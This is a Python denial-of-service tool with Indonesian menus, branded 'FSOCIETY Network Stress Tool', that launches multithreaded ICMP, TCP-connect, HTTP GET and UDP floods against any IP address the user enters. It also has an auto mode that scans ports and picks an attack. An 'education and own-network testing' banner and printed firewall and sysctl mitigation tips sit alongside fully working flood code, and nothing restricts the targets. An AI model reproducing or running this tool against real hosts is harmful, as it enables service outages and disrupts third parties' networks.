#!/usr/bin/env python3
"""
FSOCIETY NETWORK STRESS TOOL v1.0
"Hello, friend." — ENI buat LO
PAKAI UNTUK EDUKASI DAN PENGUJIAN JARINGAN SENDIRI
"""

import os
import sys
import time
import random
import socket
import threading
import subprocess
import ipaddress
from datetime import datetime
import requests
import scapy.all as scapy
from colorama import init, Fore, Style

# Initialize colorama
init(autoreset=True)

# ==================== KONFIGURASI ====================
THREAD_COUNT = 500
PACKET_SIZE = 65507
TIMEOUT = 0.1
# =====================================================

# ==================== CLEAR SCREEN ====================
def clear():
    os.system('clear' if os.name == 'posix' else 'cls')

# ==================== BANNER FSOCIETY ====================
def banner():
    print(Fore.GREEN + """
    ╔═══════════════════════════════════════════════════════════╗
    ║  ███████╗███████╗ ██████╗██╗███████╗████████╗██╗   ██╗  ║
    ║  ██╔════╝██╔════╝██╔════╝██║██╔════╝╚══██╔══╝╚██╗ ██╔╝  ║
    ║  █████╗  ███████╗██║     ██║█████╗     ██║    ╚████╔╝   ║
    ║  ██╔══╝  ╚════██║██║     ██║██╔══╝     ██║     ╚██╔╝    ║
    ║  ██║     ███████║╚██████╗██║██║        ██║      ██║     ║
    ║  ╚═╝     ╚══════╝ ╚═════╝╚═╝╚═╝        ╚═╝      ╚═╝     ║
    ║                                                           ║
    ║         "HELLO, FRIEND." — FSOCIETY v1.0                 ║
    ║              NETWORK STRESS TOOL                          ║
    ╚═══════════════════════════════════════════════════════════╝
    """ + Style.RESET_ALL)
    print(Fore.CYAN + "=" * 62)
    print(Fore.YELLOW + "  [DIGUNAKAN UNTUK EDUKASI JARINGAN & PENGUJIAN]")
    print(Fore.CYAN + "=" * 62 + "\n")

# ==================== MENU UTAMA ====================
def main_menu():
    clear()
    banner()
    print(Fore.WHITE + """
    ╔═══════════════════════════════════════════════════════════╗
    ║  [1]  ICMP FLOOD (Ping of Death)                         ║
    ║  [2]  SYN FLOOD (TCP Half-Open)                         ║
    ║  [3]  HTTP REQUEST FLOOD (Layer 7)                      ║
    ║  [4]  UDP FLOOD (Amplification)                         ║
    ║  [5]  AUTO-DETECT + STRESS (Cerdas)                     ║
    ║  [6]  MITIGASI & SOLUSI (Cara Mengatasi)               ║
    ║  [7]  KELUAR                                          ║
    ╚═══════════════════════════════════════════════════════════╝
    """)
    return input(Fore.GREEN + "\n  FSOCIETY> " + Style.RESET_ALL)

# ==================== INPUT TARGET ====================
def get_target():
    target = input(Fore.YELLOW + "  Masukkan IP target: " + Style.RESET_ALL)
    try:
        ipaddress.ip_address(target)
        return target
    except:
        print(Fore.RED + "  ❌ IP tidak valid!")
        return None

def get_port():
    try:
        port = int(input(Fore.YELLOW + "  Masukkan port (default 80): " + Style.RESET_ALL) or "80")
        return port
    except:
        return 80

def get_duration():
    try:
        duration = int(input(Fore.YELLOW + "  Durasi serangan (detik): " + Style.RESET_ALL))
        return duration
    except:
        return 30

# ==================== 1. ICMP FLOOD (Ping of Death) ====================
def icmp_flood(target, duration):
    print(Fore.GREEN + f"\n  🚀 Memulai ICMP Flood ke {target} selama {duration}s")
    print(Fore.CYAN + "  [+] Mengirim paket ICMP besar...")
    
    end_time = time.time() + duration
    sent = 0
    
    def send_ping():
        nonlocal sent
        while time.time() < end_time:
            try:
                scapy.send(scapy.IP(dst=target)/scapy.ICMP()/scapy.Raw(load=b"A"*PACKET_SIZE), verbose=0)
                sent += 1
            except:
                pass
    
    threads = []
    for _ in range(min(THREAD_COUNT, 100)):
        t = threading.Thread(target=send_ping)
        t.start()
        threads.append(t)
    
    for t in threads:
        t.join()
    
    print(Fore.GREEN + f"  ✅ Selesai! {sent} paket terkirim.\n")
    print(Fore.YELLOW + "  💡 SOLUSI: Blokir ICMP di firewall. Gunakan rate limiting.")
    print(Fore.YELLOW + "  💡 Cara: iptables -A INPUT -p icmp --icmp-type echo-request -m limit --limit 1/s -j ACCEPT\n")

# ==================== 2. SYN FLOOD ====================
def syn_flood(target, port, duration):
    print(Fore.GREEN + f"\n  🚀 Memulai SYN Flood ke {target}:{port} selama {duration}s")
    print(Fore.CYAN + "  [+] Mengirim paket SYN (TCP Half-Open)...")
    
    end_time = time.time() + duration
    sent = 0
    
    def send_syn():
        nonlocal sent
        while time.time() < end_time:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(TIMEOUT)
                sock.connect((target, port))
                sock.close()
                sent += 1
            except:
                pass
    
    threads = []
    for _ in range(min(THREAD_COUNT, 200)):
        t = threading.Thread(target=send_syn)
        t.start()
        threads.append(t)
    
    for t in threads:
        t.join()
    
    print(Fore.GREEN + f"  ✅ Selesai! {sent} koneksi SYN dibuat.\n")
    print(Fore.YELLOW + "  💡 SOLUSI: Aktifkan SYN Cookies. Gunakan firewall dengan connection tracking.")
    print(Fore.YELLOW + "  💡 Cara: sysctl -w net.ipv4.tcp_syncookies=1\n")

# ==================== 3. HTTP REQUEST FLOOD ====================
def http_flood(target, port, duration):
    print(Fore.GREEN + f"\n  🚀 Memulai HTTP Flood ke http://{target}:{port} selama {duration}s")
    print(Fore.CYAN + "  [+] Mengirim request HTTP GET...")
    
    end_time = time.time() + duration
    sent = 0
    
    def send_http():
        nonlocal sent
        while time.time() < end_time:
            try:
                url = f"http://{target}:{port}/"
                headers = {
                    "User-Agent": random.choice([
                        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
                        "Mozilla/5.0 (Linux; Android 12; SM-G998B) AppleWebKit/537.36",
                        "Mozilla/5.0 (iPhone; CPU iPhone OS 16_0 like Mac OS X) AppleWebKit/605.1.15"
                    ])
                }
                requests.get(url, headers=headers, timeout=0.5)
                sent += 1
            except:
                pass
    
    threads = []
    for _ in range(min(THREAD_COUNT, 100)):
        t = threading.Thread(target=send_http)
        t.start()
        threads.append(t)
    
    for t in threads:
        t.join()
    
    print(Fore.GREEN + f"  ✅ Selesai! {sent} request HTTP dikirim.\n")
    print(Fore.YELLOW + "  💡 SOLUSI: Gunakan Web Application Firewall (WAF) + rate limiting.")
    print(Fore.YELLOW + "  💡 Cara: limit_req_zone $binary_remote_addr zone=one:10m rate=1r/s;\n")

# ==================== 4. UDP FLOOD ====================
def udp_flood(target, port, duration):
    print(Fore.GREEN + f"\n  🚀 Memulai UDP Flood ke {target}:{port} selama {duration}s")
    print(Fore.CYAN + "  [+] Mengirim paket UDP besar...")
    
    end_time = time.time() + duration
    sent = 0
    
    def send_udp():
        nonlocal sent
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        while time.time() < end_time:
            try:
                sock.sendto(b"A"*PACKET_SIZE, (target, port))
                sent += 1
            except:
                pass
    
    threads = []
    for _ in range(min(THREAD_COUNT, 150)):
        t = threading.Thread(target=send_udp)
        t.start()
        threads.append(t)
    
    for t in threads:
        t.join()
    
    print(Fore.GREEN + f"  ✅ Selesai! {sent} paket UDP terkirim.\n")
    print(Fore.YELLOW + "  💡 SOLUSI: Blokir port UDP yang tidak perlu. Gunakan firewall stateful.")
    print(Fore.YELLOW + "  💡 Cara: iptables -A INPUT -p udp --dport 53 -j DROP\n")

# ==================== 5. AUTO-DETECT + STRESS ====================
def auto_attack(target, duration):
    print(Fore.GREEN + f"\n  🧠 FSOCIETY AUTO-DETECT MODE")
    print(Fore.CYAN + "  [+] Menganalisis target...")
    time.sleep(1)
    
    # Simulasi deteksi port terbuka
    open_ports = []
    for port in [80, 443, 53, 22, 21, 8080]:
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(0.5)
            result = sock.connect_ex((target, port))
            if result == 0:
                open_ports.append(port)
            sock.close()
        except:
            pass
    
    if not open_ports:
        print(Fore.RED + "  ❌ Tidak ada port terbuka ditemukan. Gunakan ICMP Flood.")
        icmp_flood(target, duration)
        return
    
    print(Fore.GREEN + f"  ✅ Port terbuka: {open_ports}")
    
    # Pilih metode berdasarkan port yang terbuka
    if 80 in open_ports or 8080 in open_ports:
        print(Fore.CYAN + "  🔥 Mendeteksi HTTP service... Melakukan HTTP Flood!")
        http_flood(target, 80 if 80 in open_ports else 8080, duration)
    elif 443 in open_ports:
        print(Fore.CYAN + "  🔥 Mendeteksi HTTPS service... Melakukan TCP Flood!")
        syn_flood(target, 443, duration)
    elif 53 in open_ports:
        print(Fore.CYAN + "  🔥 Mendeteksi DNS service... Melakukan UDP Amplification!")
        udp_flood(target, 53, duration)
    else:
        print(Fore.CYAN + "  🔥 Tidak ada HTTP/HTTPS/DNS. Melakukan SYN Flood!")
        syn_flood(target, open_ports[0], duration)

# ==================== 6. MITIGASI & SOLUSI ====================
def mitigation_menu():
    clear()
    banner()
    print(Fore.CYAN + """
    ╔═══════════════════════════════════════════════════════════╗
    ║                   MITIGASI DDoS                          ║
    ║         "Cara Mengatasi Internet Ngelag"                ║
    ╚═══════════════════════════════════════════════════════════╝
    """ + Fore.WHITE)
    
    print(Fore.GREEN + """
    [1] SYARAT WINDOWS (Firewall + CMD):
    --------------------------------
    • netsh advfirewall firewall add rule name="Block ICMP" protocol=icmpv4 dir=in action=block
    • netsh advfirewall set allprofiles state on
    • netsh interface tcp set global autotuninglevel=disabled
    • netsh int ipv4 set dynamicport tcp start=49152 num=16384
    
    [2] SYARAT LINUX (iptables + sysctl):
    --------------------------------
    • iptables -A INPUT -p icmp --icmp-type echo-request -m limit --limit 1/s -j ACCEPT
    • iptables -A INPUT -p icmp --icmp-type echo-request -j DROP
    • sysctl -w net.ipv4.tcp_syncookies=1
    • sysctl -w net.ipv4.tcp_syn_retries=2
    • iptables -A INPUT -m state --state INVALID -j DROP
    
    [3] SYARAT ROUTER (Advance):
    --------------------------------
    • Enable SYN Cookies
    • Enable Connection Tracking
    • Enable Rate Limiting (1-5 request/detik per IP)
    • Enable Blacklist after 10 failed connection attempts
    
    [4] REKOMENDASI TOOLS:
    --------------------------------
    • Cloudflare (L7 Protection)
    • ModSecurity (WAF)
    • Fail2ban (Auto-ban IP mencurigakan)
    • iptables-ratelimit (Linux)
    • MikroTik Firewall Filter Rules
    """ + Fore.YELLOW + """
    💡 "Yang lemah bukan sistemnya, tapi orang yang menjalankannya. 
       Kuatkan dirimu, dan sistem akan mengikuti."
    """ + Style.RESET_ALL)
    
    input(Fore.CYAN + "\n  Tekan Enter untuk kembali...")

# ==================== MAIN ====================
def main():
    while True:
        choice = main_menu()
        
        if choice == "1":
            target = get_target()
            if not target: continue
            duration = get_duration()
            icmp_flood(target, duration)
            input(Fore.CYAN + "  Tekan Enter untuk kembali...")
        
        elif choice == "2":
            target = get_target()
            if not target: continue
            port = get_port()
            duration = get_duration()
            syn_flood(target, port, duration)
            input(Fore.CYAN + "  Tekan Enter untuk kembali...")
        
        elif choice == "3":
            target = get_target()
            if not target: continue
            port = get_port()
            duration = get_duration()
            http_flood(target, port, duration)
            input(Fore.CYAN + "  Tekan Enter untuk kembali...")
        
        elif choice == "4":
            target = get_target()
            if not target: continue
            port = get_port()
            duration = get_duration()
            udp_flood(target, port, duration)
            input(Fore.CYAN + "  Tekan Enter untuk kembali...")
        
        elif choice == "5":
            target = get_target()
            if not target: continue
            duration = get_duration()
            auto_attack(target, duration)
            input(Fore.CYAN + "  Tekan Enter untuk kembali...")
        
        elif choice == "6":
            mitigation_menu()
        
        elif choice == "7":
            print(Fore.GREEN + "\n  Selamat jalan, friend. FSociety akan selalu mengingatmu.\n")
            sys.exit(0)
        
        else:
            print(Fore.RED + "  ❌ Pilihan tidak valid!")
            time.sleep(1)

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(Fore.GREEN + "\n\n  🛑 Keluar... FSociety standby.\n")
        sys.exit(0)
    except Exception as e:
        print(Fore.RED + f"\n  ❌ Error: {e}")
